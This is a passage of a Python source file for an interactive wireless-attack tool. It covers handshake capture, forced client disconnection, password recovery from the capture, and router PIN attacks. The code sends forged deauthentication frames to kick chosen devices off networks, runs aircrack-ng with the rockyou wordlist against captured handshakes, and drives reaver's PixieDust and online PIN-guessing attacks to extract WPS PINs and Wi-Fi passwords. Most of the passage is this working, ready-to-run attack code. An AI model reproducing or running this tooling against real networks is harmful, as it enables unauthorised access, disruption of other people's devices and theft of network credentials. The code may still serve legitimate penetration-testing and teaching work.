              '  and kick a WPA2-logged device (on mixed WPA2/WPA3 networks phones usually pick WPA2).')
        return
    print('  No handshake messages were heard at all, so the capture was removed. In order of\n'
          '  likelihood:')
    if stats['kicks'] and net.get('pmf') in ('required', 'capable'):
        print('  1. The kick did not land: on a PMF (802.11w) network WPA3-logged clients ignore\n'
              '     forged deauth frames BY DESIGN — the device never left, so it never re-logged\n'
              '     in. Pick a WPA2-logged device, or use "wait for a natural login" instead.')
    else:
        print('  1. The device did not reconnect within the wait (it may be asleep, or out of range).\n'
              '     Run it again with a longer wait, or pick a device that is actively transmitting.')
    print('  2. The router and the device may be on another channel than the capture is listening\n'
          '     on — re-scan (option 12) and pick this network again so the channel is re-tuned.')


def resolve_wordlist(a):
    """Path of the wordlist for the aircrack-ng step, or None when there is none.

    Order: --wordlist on the command line, Kali's rockyou (the .gz is unpacked by the caller),
    then the user is asked (empty answer = skip the password check, keeping the capture)."""
    if getattr(a, 'wordlist', None):
        if os.path.isfile(a.wordlist): return a.wordlist
        print('WARNING: --wordlist %s is not a file; ignoring it.' % a.wordlist)
    for p in ('/usr/share/wordlists/rockyou.txt', '/usr/share/wordlists/rockyou.txt.gz'):
        if os.path.isfile(p): return p
    wl = ask('path of a wordlist to attack the password with (Enter to skip the check)')
    if not wl: return None
    if not os.path.isfile(wl):
        print('not a file: %s' % wl)
        return None
    return wl


def crack_with_aircrack(a, path, bssid, ssid):
    """The offline password check of option 16: aircrack-ng against the captured handshake.

    aircrack-ng is installed on demand first (every major distribution packages it); the
    wordlist comes from --wordlist / rockyou / the user. A .gz wordlist is unpacked to a
    temporary file. Returns the recovered password, or None. Ctrl-C stops the check and
    returns to the menu — the capture file stays for a later run.
    """
    ac = ensure_aircrack(a)
    if not ac:
        print('aircrack-ng could not be installed automatically. The capture is kept, and any\n'
              'machine with aircrack-ng can attack it with:\n  aircrack-ng -w <wordlist> -b %s %s'
              % (d.macs(bssid), path))
        return None
    wl = resolve_wordlist(a)
    if not wl:
        print('\nNo wordlist, so the password check is skipped. A wordlist is a plain text file\n'
              'with one candidate password per line — the classic one is rockyou (14 million\n'
              'passwords):\n'
              '  Kali:          sudo apt install wordlists && sudo gunzip /usr/share/wordlists/rockyou.txt.gz\n'
              '  other systems: download rockyou.txt, then re-run and give its path (or use --wordlist)\n'
              'The capture is saved, so the check can be re-run at any time:\n'
              '  aircrack-ng -w <wordlist> -b %s %s' % (d.macs(bssid), path))
        return None
    tmp = None
    if wl.endswith('.gz'):
        print('Unpacking the wordlist (rockyou.txt.gz is ~130 MB once unpacked) ...')
        fd, tmp = tempfile.mkstemp(prefix='wordlist-', suffix='.txt'); os.close(fd)
        try:
            with gzip.open(wl, 'rb') as fin, open(tmp, 'wb') as fout: shutil.copyfileobj(fin, fout)
        except OSError as e:
            os.unlink(tmp); tmp = None
            print('could not unpack %s: %s — pass the unpacked .txt path instead' % (wl, e))
            return None
        wl = tmp
    try:
        rc, out, interrupted = _stream_external([ac, '-w', wl, '-b', d.macs(bssid), path])
        m = re.search(r'KEY FOUND!?\s*\[\s*(.*?)\s*\]', out)
        if m:
            print('\nPASSWORD RECOVERED — the Wi-Fi password of "%s" is:\n  %s' % (ssid, m.group(1)))
            print('  (aircrack-ng found it in the wordlist; this is exactly what a leaked-password\n'
                  '  dictionary does to a weak WPA2 password. A long random password would have survived.)')
            return m.group(1)
        if 'not in dictionary' in out.lower():
            print('\nPassword NOT recovered — it is simply not in the wordlist used. That is the\n'
                  '  expected outcome for a good password. Try a bigger wordlist (rockyou) or hashcat\n'
                  '  with GPU rules; the capture is kept:\n  %s' % path)
        elif 'handshake' in out.lower():
            print('\naircrack-ng sees no usable handshake for %s in the capture — the messages may\n'
                  '  have been split across files or arrived before the capture started. Run option 16\n'
                  '  again (the kick usually fixes this in one go). The file is kept:\n  %s'
                  % (d.macs(bssid), path))
        else:
            print('\naircrack-ng ended without a verdict (exit %s). Its last lines:\n  %s'
                  % (rc, '\n  '.join(out.strip().splitlines()[-4:])))
        if interrupted: print('\n(check stopped — back at the menu)')
        return None
    finally:
        if tmp: os.unlink(tmp)


# ---------------------------------------------------------------------------
# Option 18 — the live signal-strength view. The sniffer already measures every frame's dBm
# (radiotap) and keeps a smoothed value per network; this shows it, live: the selected router
# first (marked *), every neighbour below it, with a bar, a trend arrow and the selected
# router's beacons-per-second (proof the adapter is really receiving). It doubles as the
# "where do I put the adapter" helper — and is watchdog-protected like every other screen.
# ---------------------------------------------------------------------------

def _sig_bar(sig):
    """A 12-char bar for a dBm value: -90..-30 dBm maps to 0..10 blocks."""
    if sig is None: return '[' + '.' * 10 + ']'
    lvl = int(round((min(-30, max(-90, sig)) + 90) / 6.0))
    return '[' + '#' * lvl + '.' * (10 - lvl) + ']'


def menu_signal_watch(a, sn, bssid, net, ssid):
    """Menu option 18: watch the routers' signal strength, live.

    The selected router (marked with *) and every other network heard, with the signal being
    measured right now, its channel, a bar and a trend arrow, refreshed in place every second
    (on a terminal; piped output simply appends, which keeps every refresh in logs and tests).
    Enter, 'q' or Ctrl-C returns to the menu. The adapter watchdog protects it: an adapter
    that fell out of monitor mode or a dead capture is recovered on the spot and the view
    carries on.
    """
    print('\n  Live signal view — "%s" is the router marked with *. Enter or q (or Ctrl-C) stops it.' % ssid)
    print('  dBm guide: -30 excellent  -50 good  -60 fair  -70 weak  -80 very weak  below -90 unusable\n')
    stop = threading.Event()
    def _reader():
        # Reading stdin in its own thread keeps the refresh loop free of blocking reads; any
        # line (Enter = empty), EOF or error stops the view — scripted runs never hang here.
        try:
            for line in sys.stdin:
                if line.strip().lower() in ('', 'q', 'quit'): stop.set(); return
        except Exception:
            pass
        finally:
            stop.set()
    try: threading.Thread(target=_reader, daemon=True).start()
    except Exception: stop.set()
    hist = {}                # bssid -> [(t, sig), ...]  last 30 samples per network (trend arrows)
    prev_n = {}              # bssid -> beacon count at the previous refresh (beacons/s)
    rates = []               # the selected router's beacons/s, last 5 refreshes (averaged)
    drawn = 0                # lines the previous refresh printed (in-place redraw bookkeeping)
    def render():
        nonlocal drawn
        now = time.time()
        # Adapter health first: a dead capture or a lost monitor mode is recovered immediately
        # (the watchdog's own 2 s poll is the backstop).
        if sn.dead or not _iface_is_monitor(a.iface):
            if not recover_capture('the live signal view'):
                stop.set()
                print('\n  The capture is dead and automatic recovery failed — back at the menu.')
                return
        with sn.lock:
            items = list(sn.nets.items())
        def _sigkey(n):
            s = n.get('sig')
            return s if s is not None else -1000
        items.sort(key=lambda kv: (kv[0] != bssid, -_sigkey(kv[1])))
        lines = ['  %s  %d network(s), signal as measured right now  (watchdog recoveries: %d)'
                 % (time.strftime('%H:%M:%S'), len(items), _GUARD.recoveries if _GUARD else 0)]
        for b, n in items:
            s = n.get('sig')
            h = hist.setdefault(b, [])
            if s is not None: h.append((now, s)); del h[:-30]
            trend = '?'
            if len(h) >= 2:
                old = None
                for t, v in h[:-1]:
                    if now - t >= 4.0: old = v
                if old is not None and s is not None:
                    trend = '^' if s > old + 2 else ('v' if s < old - 2 else '=')
            cnt = n.get('n', 0)
            rate = ''
            if b == bssid:
                r = max(0, cnt - prev_n.get(b, cnt))
                rates.append(r); del rates[:-5]
                rate = '  %d b/s' % (sum(rates) // max(1, len(rates)))
            prev_n[b] = cnt
            lines.append('  %s %s  %-14s ch %-3s %-8s %s  %s%s'
                         % ('*' if b == bssid else ' ', d.macs(b), (n['ssid'] or '(hidden)')[:14],
                            n['ch'] or '?', fmt_sig(s), _sig_bar(s), trend, rate))
        if not items:
            lines.append('  (no network heard — the watchdog message above says what happened)')
        # In-place refresh on a terminal (move up over the previous table, clear, rewrite);
        # piped/non-tty output simply appends so logs and the tests keep every refresh.
        if sys.stdout.isatty() and drawn:
            sys.stdout.write('\x1b[%dA\x1b[J' % (drawn - 1))
        print('\n'.join(lines)); sys.stdout.flush()
        drawn = len(lines)
    try:
        while True:
            render()                      # at least one refresh always happens
            if stop.wait(1.0): break       # 1 Hz; Enter/q/Ctrl-C wakes it instantly
    except KeyboardInterrupt:
        pass
    print('\n  Signal view closed — back at the menu.')




def menu_handshake_capture(a, sn, bssid, net, ssid):
    """Menu option 16: record a client's 4-way handshake, then offer the offline password check.

    Two ways to get one: kick a connected device (it re-logs in within seconds — the same
    deauth engine as option 14, one burst now and every 15 s until the handshake shows), or
    wait for any device to log in by itself (nothing is transmitted). The result is a pcap
    file plus a plain-English verdict; when the capture is complete, the aircrack-ng check
    is offered on the spot (the tool installs itself on demand, a wordlist is needed).
    """
    i = choose('How should the login be captured?', [
        'kick a device off — it reconnects within seconds and its login is recorded',
        'wait for a device to log in by itself (nothing is transmitted)'], allow_none=True)
    if i is None: return
    victim = None
    if i == 0:
        v = pick_victim(sn, bssid, a, role='to kick off so its login is recorded')
        if not v:
            print('No device selected. Returning to the menu.'); return
        victim = v
    who = d.macs(victim) if victim is not None else 'any device that logs in'
    if not confirm('\nCapture the WPA/WPA2 login handshake of "%s".\n'
                   '  Target: %s.\n'
                   '  A pcap file records everything on this channel until one complete 4-way\n'
                   '  handshake is in it (up to 3 min; Ctrl-C stops early and keeps what there is).\n'
                   '  Afterwards the script offers the offline password check (aircrack-ng, needs\n'
                   '  a wordlist).%s'
                   % (ssid, who, pmf_note(net) if victim is not None else '')): return
    stats = capture_wpa_handshake(a, sn, bssid, net, ssid, victim)
    _handshake_report(stats, net, ssid)
    if stats['complete'] and not stats['sae'] and not getattr(a, 'dry_run', False):
        if confirm('\nTry to recover the Wi-Fi password from this handshake now?\n'
                   '  Offline dictionary check with aircrack-ng against a wordlist (rockyou is used\n'
                   '  automatically on Kali; nothing is transmitted).'):
            crack_with_aircrack(a, stats['path'], bssid, ssid)


# ---------------------------------------------------------------------------
# Option 17 — the WPS attack, driven by the ready-made reaver (with wash as the state probe).
#
# wash reports what the AP's WPS advertises (version, locked or not); reaver then runs either
# the offline PixieDust attack (-K 1, fast, only vulnerable routers — needs a 1.6.x reaver,
# which Debian/Ubuntu's 1.4 package predates, so the build is probed first) or the classic
# online PIN guessing (works on more routers, runs for hours, can lock the AP's WPS). The
# script owns the stopping (time / Ctrl-C), the drift guard and the honest verdicts: PIN and
# password when they fall, the exact reaver failure line when they do not.
# ---------------------------------------------------------------------------

def wash_probe(wash_path, iface, bssid, net, secs=12.0):
    """Ask wash what WPS state this AP advertises. Returns {'locked': bool|None, 'ver': str,
    'rssi': str, 'line': str} or None when wash heard nothing from this AP / failed.

    wash listens forever by design; one beacon is all the information there is, so it is
    stopped after `secs` seconds. The BSSID row is matched case-insensitively and parsed;
    when the columns do not match the expected shape, the raw line is still returned so the
    report can show it verbatim instead of guessing.
    """
    argv = [wash_path, '-i', iface]
    if net.get('ch'): argv += ['-c', str(net['ch'])]
    p = None; out = []
    try:
        p = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
        def _reader():
            try:
                for line in p.stdout: out.append(line)
            except (OSError, ValueError): pass
        threading.Thread(target=_reader, daemon=True).start()
        time.sleep(secs)
    except KeyboardInterrupt:
        pass                                        # stop the probe and report what there is
    finally:
        if p is not None:
            p.terminate()
            try: p.wait(timeout=3)
            except subprocess.TimeoutExpired: p.kill(); p.wait()
    want = d.macs(bssid).lower()
    for line in ''.join(out).splitlines():
        if want in line.lower():
            m = re.match(r'\s*([0-9A-Fa-f:]{17})\s+(\d+)\s+(-?\d+)\s+(\S+)\s+(Yes|No)\s+(.*)', line, re.I)
            if m:
                return {'locked': m.group(5).lower() == 'yes', 'ver': m.group(4), 'rssi': m.group(3),
                        'line': line.strip()}
            return {'locked': None, 'ver': '?', 'rssi': '', 'line': line.strip()}
    return None


def menu_wps_attack(a, sn, bssid, net, ssid):
    """Menu option 17: the WPS attack with reaver — PixieDust when this build can, else online PINs.

    reaver (and wash, when the package ships it) installs itself on demand the first time the
    option is picked — the same one-yes/no bootstrap as mdk3. wash reports the AP's WPS state
    first, then the attack mode is chosen, then the same attack-time prompt as options 14/15.
    """
    rv = ensure_reaver(a)
    if not rv:
        print('Option 17 needs reaver — back at the menu (everything else still works).')
        return
    path, wash_path, pixie = rv
    if wash_path and not getattr(a, 'dry_run', False):
        print('\nChecking what WPS "%s" advertises (wash, about 12 s) ...' % ssid)
        w = wash_probe(wash_path, a.iface, bssid, net)
        if w:
            state = 'LOCKED — the router refuses WPS attempts for a while after failed ones' if w['locked'] \
                    else 'not locked — the router accepts WPS attempts'
            print('  WPS: version %s, %s (signal %s dBm).' % (w['ver'], state, w['rssi'] or '?'))
            if w['locked']:
                print('  (a locked AP makes both attacks slow: expect ~60 s waits between attempts.)')
        else:
            print('  wash heard nothing from this AP (it may not answer WPS probes). Continuing anyway.')
    if not pixie:
        print("\nNote: this reaver build (%s) is too old for the PixieDust attack — Debian and Ubuntu\n"
              "ship reaver 1.4, which predates it. Only the online PIN guessing is available; the\n"
              "modern fork that has it: %s" % (path, REAVER_BUILD_HINT))
    rows = []
    if pixie:
        rows.append('PixieDust attack — offline and fast (seconds to minutes) when it works;\n'
                    '                    only succeeds on routers vulnerable to it')
    rows.append('online PIN guessing — works on more routers, but runs for HOURS and can\n'
                '                    lock the router\'s WPS after failed attempts')
    i = choose('WPS attack mode:', rows, allow_none=True)
    if i is None: return
    pixie_mode = bool(pixie and i == 0)
    duration = ask_attack_duration(a)
    mode = 'offline PixieDust (-K 1)' if pixie_mode else 'online PIN guessing, one PIN at a time'
    if not confirm('\nWPS attack against %s "%s" with reaver.\n'
                   '  Engine: %s. Mode: %s. Duration: %s.\n'
                   '  reaver associates with the router repeatedly; when the PIN falls, the Wi-Fi\n'
                   '  password follows. The online mode is slow and can lock WPS; PixieDust simply\n'
                   '  fails on routers that are not vulnerable to it. Stop any time with Ctrl-C.'
                   % (d.macs(bssid), ssid, path, mode, fmt_duration(duration))): return
    wps_attack(a, sn, path, bssid, net, ssid, pixie=pixie_mode, duration=duration)


def wps_attack(a, sn, reaver_path, bssid, net, ssid, pixie=True, duration=None):
    """Run the WPS attack and watch the air while it runs — option 17's engine.

    reaver talks to the AP's WPS registrar itself (association, the M1-M7 exchanges, PIN
    guessing or the PixieDust computation), so this function owns the stopping: the time you
    set, or Ctrl-C (reaver gets the same signal through the terminal, with a terminate as
    backstop). reaver's output is streamed live and parsed for the results (PIN, PSK,
    rate-limiting), the interface is drift-guarded like every other attack, and the
    end-of-attack verdict reports the found secrets — or the exact reason they did not fall.
    Returns the stats dict (secs, stopped_by, exited, tries, pin, psk, locked).
    """
    bssid = d.mac(bssid)
    net = net or {}
    dry = getattr(a, 'dry_run', False)
    stats = dict(secs=0.0, stopped_by='', exited=None, tries=0, pin=None, psk=None, locked=False)
    argv = [reaver_path, '-i', a.iface, '-b', d.macs(bssid)]
    if net.get('ch'): argv += ['-c', str(net['ch'])]
    if pixie: argv += ['-K', '1']
    argv += ['-vv']
    mode = 'PixieDust (offline)' if pixie else 'online PIN guessing'
    print('\nWPS attack (%s): %s, channel %s.' % (mode, d.macs(bssid), net.get('ch') or '?'))
    print('  Duration: %s. Stop early with Ctrl-C.' % fmt_duration(duration))
    if dry: print('  (dry-run: no frames are transmitted)')
    print('$ ' + ' '.join(argv) + '\n'); sys.stdout.flush()
    if dry:
        stats['stopped_by'] = 'dry-run'
        _wps_report(stats, [], pixie, ssid, True, argv, a, bssid)
        return stats
    p = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
    out = []
    def _reader():                       # stream reaver's own progress lines as they arrive
        try:
            for line in p.stdout: out.append(line); sys.stdout.write(line)
        except (OSError, ValueError): pass
    threading.Thread(target=_reader, daemon=True).start()
    parsed = 0                           # lines of `out` already folded into stats
    tick, last_status = 0.25, 0.0
    next_drift = time.monotonic() + 10.0
    t0 = time.monotonic()
    try:
        while True:
            mono = time.monotonic()
            stats['secs'] = mono - t0
            if sn.dead and not recover_capture('the WPS attack watch'):
                stats['stopped_by'] = 'capture died'
                print('\n  capture died — cannot watch the air; stopping.'); break
            if duration is not None and mono - t0 >= duration:
                stats['stopped_by'] = 'time'; break
            rc = p.poll()
            if rc is not None:
                stats['stopped_by'] = 'reaver exited'
                stats['exited'] = rc
                break
            # fold the new output lines into the stats as they arrive
            while parsed < len(out):
                line = out[parsed]; parsed += 1
                low = line.lower()
                if 'trying pin' in low: stats['tries'] += 1
                mpin = re.search(r'WPS\s*PIN\b[^0-9]*(\d{4,8})', line, re.I)
                if mpin: stats['pin'] = mpin.group(1)
                mpsk = re.search(r'WPA\s*PSK\b\s*:?\s*(.*?)\s*$', line, re.I)
                if mpsk:
                    psk = mpsk.group(1).strip().strip('"\'')
                    if psk: stats['psk'] = psk
                if 'lock' in low or 'rate limit' in low: stats['locked'] = True
            # --- status line ---
            if mono - last_status >= 1.0:
                last_status = mono
                state = 'PINs tried: %d' % stats['tries']
                if stats['pin']: state = 'PIN FOUND: %s' % stats['pin']
                if stats['locked']: state += ' (WPS locked / rate-limited)'
                print('\r  [%6.1fs] reaver running | %s   ' % (stats['secs'], state), end='', flush=True)
            # --- drift guard (same as options 14/15): NM pulling the iface off-channel ---
            if mono >= next_drift and net.get('ch'):
                next_drift = mono + 10.0
                info = iw_info(a.iface) or {}
                if info.get('type') != 'monitor' or info.get('channel') != net['ch']:
                    print('\n  PROBLEM: %s drifted (type=%s channel=%s, want monitor on %s) — retuning.'
                          % (a.iface, info.get('type', '?'), info.get('channel', '?'), net['ch']))
                    set_channel(a.iface, net['ch'], quiet=True)
            time.sleep(tick)
    except KeyboardInterrupt:
        stats['stopped_by'] = 'Ctrl-C'
        print('\n  Ctrl-C — stopping reaver (it got the same signal; giving it a moment) ...')
    finally:
        try:
            p.wait(timeout=2)
        except subprocess.TimeoutExpired:
            p.terminate()
            try: p.wait(timeout=3)
            except subprocess.TimeoutExpired: p.kill(); p.wait()
        try: p.stdout.close()
        except (OSError, ValueError): pass
    stats['secs'] = time.monotonic() - t0
    _wps_report(stats, out, pixie, ssid, dry, argv, a, bssid)
    return stats


def _wps_report(stats, out, pixie, ssid, dry, argv, a=None, bssid=None):
    """Plain-English verdict at the end of the WPS attack: the secrets, or why they did not fall."""
    print()
    title = 'WPS attack over'
    if stats['stopped_by'] == 'Ctrl-C': title += ' (stopped with Ctrl-C)'
    elif stats['stopped_by'] == 'time': title += ' (the time you set ran out)'
    elif stats['stopped_by'] == 'capture died': title += ' (capture died)'
    print('%s — %s, %d PIN attempt(s) seen.' % (title, fmt_secs(stats['secs']), stats['tries']))
    if dry:
        print('  Dry-run: nothing was transmitted. The command that would run:')
        print('    ' + ' '.join(argv))
        return
    if stats['pin']:
        pin = stats['pin']
        banner = ['*' * 78,
                  '**  WPS PIN RECOVERED: %s' % pin.ljust(66),
                  '**  The router\'s WPS accepts this PIN — re-run reaver with it (-p %s)' % pin.ljust(24),
                  '**  to read out the Wi-Fi password any time, in minutes.' .ljust(78)]
        if stats['psk']:
            banner.insert(2, '**  Wi-Fi password of "%s": %s' % (ssid, stats['psk']))
        banner.append('*' * 78)
        print()
        for line in banner: print(line)
        print('  Disable WPS on the router to close this hole.')
        return
    if stats['exited'] is not None and stats['secs'] < 10 and not stats['tries']:
        # reaver never runs forever-and-exits this fast — a startup failure, or a mode the
        # build does not have.
        print('  PROBLEM: reaver exited by itself after %.1f s (code %s), so no attack ever ran.'
              % (stats['secs'], stats['exited']))
        tail = ''.join(out).strip().splitlines()[-6:]
        for line in tail: print('  | ' + line[:100])
        if pixie and re.search(r'(unknown|invalid|unrecogni[sz]ed)[^)]*option', ''.join(out), re.I):
            print('  This reaver build is TOO OLD for the PixieDust attack (Debian/Ubuntu ship 1.4).\n'
                  '  Use the online mode, or ' + REAVER_BUILD_HINT)
        else:
            print('  Likely causes: not run as root (reaver needs it for injection), the interface\n'
                  '  not being in monitor mode, or the router refusing WPS associations entirely.')
        return
    txt = ''.join(out).lower()
    if pixie:
        if 'pin not found' in txt or 'pixiewps' in txt and 'fail' in txt:
            print('  VERDICT: this router is NOT vulnerable to the PixieDust attack — its WPS\n'
                  '    answers do not leak enough to compute the PIN offline. That is the good case\n'
                  '    for the router. The online attack (option 17, second mode) may still work, but\n'
                  '    it guesses PINs one by one: hours, and it can lock the router\'s WPS.')
        else:
            print('  VERDICT: stopped before a result. Re-run with a longer time (Enter = nonstop)\n'
                  '    and watch reaver\'s lines above for the PIN or a "pin not found" verdict.')
        if stats['locked']:
            print('  The router had its WPS LOCKED / rate-limited at some point: reaver waits those\n'
                  '    out automatically (~60 s waits), so progress is slow but not stuck.')
        return
    # online PIN guessing
    if stats['tries'] and stats['secs'] > 5:
        rate = stats['tries'] / stats['secs']
        left = max(0, 11000 - stats['tries'])
        print('  %d PIN(s) tried in %s (one every ~%.0f s%s). At this pace the whole 11,000-PIN\n'
              '  space needs roughly %s more.'
              % (stats['tries'], fmt_secs(stats['secs']), 1 / rate if rate else 0,
                 ', including lockout waits' if stats['locked'] else '',
                 fmt_duration(left / rate) if rate else 'unknown time'))
    elif not stats['tries']:
        print('  No PIN attempt was seen in reaver\'s output — see its lines above for the reason\n'
              '  (WPS refused entirely, or the router out of range).')
    if stats['locked']:
        print('  The router LOCKED its WPS (rate-limiting after failed attempts). reaver waits it\n'
              '  out automatically; expect very slow progress, and consider PixieDust instead if\n'
              '  this reaver build supports it.')
    print('  When the PIN does fall (online mode), re-running with it turns minutes into seconds:\n'
          '    reaver -i %s -b %s -p <PIN>' % (getattr(a, 'iface', '<iface>'), d.macs(bssid)))


def ensure_monitor_iface(a):
    """Find a wireless interface and make sure it is in monitor mode. Sets a.iface in place.

    If a monitor-mode interface already exists, uses it (picks if several). Otherwise finds every
    wireless interface, asks the user which to convert (or auto-picks if only one), tells
    NetworkManager to leave it alone, and puts it into monitor mode.
    """
    if a.iface: return
    mons = [i for i in os.listdir('/sys/class/net') if open('/sys/class/net/%s/type' % i).read().strip() == '803']
    if mons:
        a.iface = mons[0] if len(mons) == 1 else mons[choose('Monitor-mode interfaces:', mons)]
        return
    # No monitor interface. Find all wireless interfaces and convert one.
    wlans = list_wireless_ifaces()
    if not wlans:
        print('No monitor-mode interface found.')
        diagnose_no_monitor_iface()
        sys.exit(1)

    # Find which interface carries the default route (internet connection).
    default_iface = None
    ip_bin = shutil.which('ip')
    if ip_bin:
        try:
            r = subprocess.run([ip_bin, 'route', 'show', 'default'], capture_output=True, text=True, timeout=2)
            for line in r.stdout.splitlines():
                if 'dev' in line:
                    parts = line.split('dev')
                    if len(parts) > 1: default_iface = parts[1].split()[0]
        except (subprocess.SubprocessError, OSError):
            pass

    # If --mon-iface was given, use it directly.
    mon_iface = getattr(a, 'mon_iface', None)
    if mon_iface and mon_iface in wlans:
        iface = mon_iface
    elif len(wlans) == 1:
        iface = wlans[0]
    else:
        # Multiple wireless adapters — prefer one that is NOT the default route,
        # so the machine stays connected to the internet.
        non_default = [w for w in wlans if w != default_iface]
        if non_default:
            iface = non_default[0] if len(non_default) == 1 else non_default[choose('Pick a monitor adapter (the other stays connected):', non_default)]
            print('\nUsing %s for monitoring — %s stays connected to the internet.' % (iface, default_iface or 'the other adapter'))
        else:
            rows = []
            for w in wlans:
                info = iw_info(w) or {}
                rows.append('%-22s type=%-10s channel=%s' % (w, info.get('type', '?'), info.get('channel', '?')))
            iface = wlans[choose('No interface in monitor mode. Pick one to convert:', rows)]

    if iface == default_iface:
        print('\nWARNING: %s carries your internet connection.' % iface)
        print('Putting it in monitor mode will disconnect you from the internet.')
        print('Consider adding a USB WiFi adapter so one stays connected while the other monitors.')

    print('\nAuto-configuring %s (telling NetworkManager to leave it alone, then switching to monitor mode) ...' % iface)
    protect_from_nm(iface)                  # do this BEFORE set_monitor_mode so NM does not grab it back
    if not set_monitor_mode(iface):
        sys.exit('could not put %s into monitor mode. See the hints above.' % iface)
    a.iface = iface


# 2.4 GHz channels 1-13, then 5 GHz non-DFS channels. DFS channels (52-144) are skipped because
# the adapter cannot switch to them freely (it would have to wait for a CAC — Channel Availability
# Check — which takes 30-60 seconds per channel).
SWEEP_CHANNELS = list(range(1, 14)) + [36, 40, 44, 48, 149, 153, 157, 161, 165]

# Filled in by _set_supported_channels() once the monitoring interface is known: the subset of
# SWEEP_CHANNELS the adapter's radio can actually tune to (5 GHz entries removed on 2.4 GHz-only
# adapters so sweeps do not waste ~15 s dwelling on channels the hardware cannot receive).
SUPPORTED_CHANNELS = None


def adapter_5ghz(iface):
    """True if the adapter's radio supports 5 GHz channels, False if not, None when undeterminable.

    Reads `iw phy <phy> info` for the interface's phy (from /sys/class/net/<iface>/phy80211) and
    looks for any advertised frequency in the 5 GHz band. `iw` output lines look like
    "  * 5180.0 MHz [36]"; 2.4 GHz lines are "  * 2412.0 MHz [1]".
    """
    if not _IW: return None
    p = '/sys/class/net/%s/phy80211' % iface
    if not os.path.exists(p): return None
    try:
        phy = os.path.basename(os.path.realpath(p))
        r = subprocess.run([_IW, 'phy', phy, 'info'], capture_output=True, text=True, timeout=5)
    except (OSError, subprocess.SubprocessError):
        return None
    if r.returncode != 0: return None
    freqs = [int(f) for f in re.findall(r'(\d{4,5})\.\d MHz', r.stdout)]
    return any(4910 <= f <= 5980 for f in freqs)


def _set_supported_channels(iface):
    """Fill SUPPORTED_CHANNELS and tell the user whether their adapter has a 5 GHz radio."""
    global SUPPORTED_CHANNELS
    five = adapter_5ghz(iface)
    if five is False:
        SUPPORTED_CHANNELS = [c for c in SWEEP_CHANNELS if c <= 14]
        print('Adapter %s: 2.4 GHz only — sweeps will skip the 5 GHz channels (saves time).' % iface)
    else:
        SUPPORTED_CHANNELS = list(SWEEP_CHANNELS)
        if five:
            print('Adapter %s: 2.4 GHz + 5 GHz capable.' % iface)
        else:
            print('Adapter %s: 5 GHz support could not be checked; 5 GHz channels will be tried and skipped if the radio refuses them.' % iface)
    return five


def count_proofs(net):
    """How many of the 10 proofs apply to this network. Used to sort the network list by attack surface."""
    psk = 2 in net['akms'] or 6 in net['akms']
    sae = 8 in net['akms']
    n = 3                    # 01 (always), 07 (always), 08 (always)
    if psk or sae: n += 2    # 02, 05
    if sae: n += 2           # 03, 10
    if psk: n += 2           # 04, 06
    n += 1                   # 09 (always, needs a PMF client)
    return n


def sweep_channels(sn, iface, nets, skip=None):
    """Dwell 1.5 s on every supported channel, accumulating beacons into sn.nets.

    `nets` is the list heard so far (used to report how many NEW networks each channel added);
    `skip` is a channel already listened on. Returns the updated sorted (bssid, net) list. Only
    channels in SUPPORTED_CHANNELS are tried, so 2.4 GHz-only adapters skip the 5 GHz dwell.
    """
    chans = SUPPORTED_CHANNELS or SWEEP_CHANNELS
    todo = [c for c in chans if c != skip]
    bands = '2.4 GHz channels 1-13' if max(chans) <= 14 else '2.4 GHz channels 1-13 + 5 GHz non-DFS'
    print('\nSweeping all supported channels (%s), 1.5 s each ...' % bands)
    failed = 0
    for ch in todo:
        if sn.dead: sys.exit('capture died during the channel sweep.')
        if not set_channel(iface, ch, quiet=True):
            failed += 1         # adapter does not support this channel; skip silently
            continue
        print('  ch %-3d ...' % ch, end='', flush=True)
        time.sleep(1.5)
        with sn.lock: new = sorted(sn.nets.items(), key=lambda kv: -kv[1]['n'])
        if len(new) > len(nets):
            print(' %d network(s)!' % (len(new) - len(nets)))
            nets = new
        else:
            print(' nothing')
    if todo and failed == len(todo):
        print('  (could not tune to any channel — is iw installed and the interface up?)')
    return nets


def channel_pass(sn, iface, nets, chans, dwell, label, retry=False):
    """Dwell on each channel of `chans`, accumulating beacons into sn.nets.

    `dwell` is seconds per channel (or a function ch -> seconds). Returns (nets, failed, pulled):
    `failed` counts channels the radio refused to tune to, `pulled` counts channels where the
    radio jumped somewhere else DURING the dwell — the signature of wpa_supplicant or
    NetworkManager still fighting for the adapter. One complete line per channel is printed
    (new network names, "nothing", or "could not tune") because a single rewriting line hides
    exactly the two failures behind "the 2.4 GHz network never shows up".
    """
    failed = pulled = 0
    for ch in chans:
        if sn.dead: sys.exit('capture died during the %s scan.' % label)
        known = {b for b, _ in nets}
        ok = set_channel(iface, ch, quiet=True)
        if not ok and retry:
            time.sleep(0.3)                 # a busy radio sometimes needs a moment; try once more
            ok = set_channel(iface, ch, quiet=True)
        if not ok:
            failed += 1
            print('  %-9s ch %-3d  could not tune to this channel' % (label, ch))
            continue
        time.sleep(dwell(ch) if callable(dwell) else dwell)
        cur = (iw_info(iface) or {}).get('channel')
        if isinstance(cur, int) and cur != ch: pulled += 1
        with sn.lock:
            fresh = [(b, n) for b, n in sn.nets.items() if b not in known]
            nets = sorted(sn.nets.items(), key=lambda kv: -kv[1]['n'])
        if fresh:
            names = ', '.join((n['ssid'] or '(hidden)') for b, n in fresh)
            print('  %-9s ch %-3d  + %d new: %s' % (label, ch, len(fresh), names))
        else:
            print('  %-9s ch %-3d  nothing' % (label, ch))
    return nets, failed, pulled


def _report_scan_problems(failed, pulled):
    """Say WHY networks are missing after a channel pass instead of looking like a dead radio."""
    if failed:
        print('  (%d channel(s) could not be tuned to — an adapter limit, or a busy radio.)' % failed)
    if pulled:
        print("  WARNING: while scanning, the radio kept jumping to another channel by itself.\n"
              "  Another program (wpa_supplicant or NetworkManager) is still controlling the adapter.\n"
              "  Stop it for this session, then run the script again:")
        print('      sudo airmon-ng check kill    (or: sudo systemctl stop NetworkManager wpa_supplicant)')


def quick_pass(sn, iface, nets, skip=None):
    """Fast pass over every supported channel except `skip`, so the FIRST network list
    covers both bands of a dual-band router.

    The initial listen only hears the channel the adapter happens to be parked on — typically the
    5 GHz channel it was associated with before going into monitor mode, which is why a dual-band
    router's 2.4 GHz network never made it into the first list. Beacons arrive roughly every 0.1 s;
    2.4 GHz channels get 1.5 s and 5 GHz ones 0.8 s (the 2.4 GHz side is the one that goes missing
    when a retune settles slowly, so it gets more beacon slots). The interface is returned to the
